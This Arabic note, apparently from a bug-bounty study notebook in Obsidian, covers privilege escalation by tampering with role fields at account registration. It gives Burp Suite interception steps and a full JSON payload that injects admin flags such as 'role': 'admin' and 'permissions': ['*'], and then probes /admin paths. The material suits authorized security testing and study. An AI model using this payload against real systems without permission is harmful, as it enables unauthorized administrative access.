> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/01-registration/README|📁 01-registration]]

---

# 👑 التسجيل بحساب مسؤول عبر تلاعب المعاملات (Role Tampering in Registration)

> **المرحلة**: 03.1 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $7,000

---

## ⚡ فحص سريع في 60 ثانية (Burp Suite)
1. افتح صفحة إنشاء الحساب وسجل بحساب جديد.
2. اعترض الطلب في **Burp Suite Proxy**.
3. أضف حقول الصلاحيات داخل كائن JSON أو كمعاملات POST:
```json
{
  "username": "hacker",
  "email": "hacker@test.com",
  "password": "Password123!",
  "role": "admin",
  "is_admin": true,
  "isAdmin": 1,
  "user_type": "administrator",
  "account_type": "superadmin",
  "permissions": ["*"]
}
```
4. أرسل الطلب، وسجل دخولك بالحساب الجديد.
5. حاول زيارة لوحة التحكم `/admin` أو `/api/admin/dashboard`. إذا فتحت معك، فالثغرة مؤكدة!
